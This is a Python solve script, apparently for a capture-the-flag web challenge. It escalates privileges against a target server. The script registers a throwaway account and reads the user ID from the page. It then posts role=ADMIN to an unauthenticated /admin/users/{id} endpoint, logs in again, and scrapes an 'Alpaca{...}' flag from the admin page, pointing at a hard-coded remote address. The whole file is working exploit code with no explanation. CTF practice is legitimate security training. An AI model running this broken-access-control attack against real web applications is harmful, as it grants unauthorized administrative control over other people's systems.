from pwn import *
import argparse
import random
import re
import string
import requests

parser = argparse.ArgumentParser()
parser.add_argument("-R", action="store_true")
args = parser.parse_args()

REMOTE_HOST = "34.170.146.252"
REMOTE_PORT = 37059
LOCAL_HOST = "localhost"
LOCAL_PORT = 3000


def build_base_url():
    if args.R:
        return f"http://{REMOTE_HOST}:{REMOTE_PORT}"
    return f"http://{LOCAL_HOST}:{LOCAL_PORT}"


def register_and_login(session, base_url, username, password):
    reg = session.post(
        f"{base_url}/user/register",
        data={"username": username, "password": password},
        allow_redirects=False,
    )
    if reg.status_code not in (302, 303):
        raise RuntimeError(f"register failed: {reg.status_code} {reg.text}")

    login = session.post(
        f"{base_url}/user/login",
        data={"username": username, "password": password},
        allow_redirects=False,
    )
    if login.status_code not in (302, 303):
        raise RuntimeError(f"login failed: {login.status_code} {login.text}")

    root = session.get(f"{base_url}/", allow_redirects=True)
    if root.status_code != 200:
        raise RuntimeError(f"root fetch failed: {root.status_code}")


def get_user_id(session, base_url):
    page = session.get(f"{base_url}/", allow_redirects=True)
    m = re.search(r"Your ID is ([^.<]+)", page.text)
    if not m:
        raise RuntimeError(f"could not find user id in page: {page.text[:500]}")
    return m.group(1)


def solve():
    base_url = build_base_url()
    username = "user_" + "".join(random.choice(string.ascii_lowercase) for _ in range(8))
    password = "pass"

    session = requests.Session()
    register_and_login(session, base_url, username, password)
    user_id = get_user_id(session, base_url)
    log.info("registered user=%s id=%s", username, user_id)

    escalate = session.post(
        f"{base_url}/admin/users/{user_id}",
        data={"role": "ADMIN"},
        allow_redirects=False,
    )
    if escalate.status_code not in (302, 303):
        raise RuntimeError(f"role escalation failed: {escalate.status_code} {escalate.text}")

    session.get(f"{base_url}/user/logout", allow_redirects=False)

    new_session = requests.Session()
    register_and_login(new_session, base_url, username, password)

    admin_page = new_session.get(f"{base_url}/admin", allow_redirects=True)
    if admin_page.status_code != 200:
        raise RuntimeError(f"admin page not accessible: {admin_page.status_code} {admin_page.text}")

    m = re.search(r"Alpaca\{[^}]+\}", admin_page.text)
    if not m:
        raise RuntimeError(f"flag not found in admin page: {admin_page.text[:500]}")
    return m.group(0)


if __name__ == "__main__":
    print(solve())
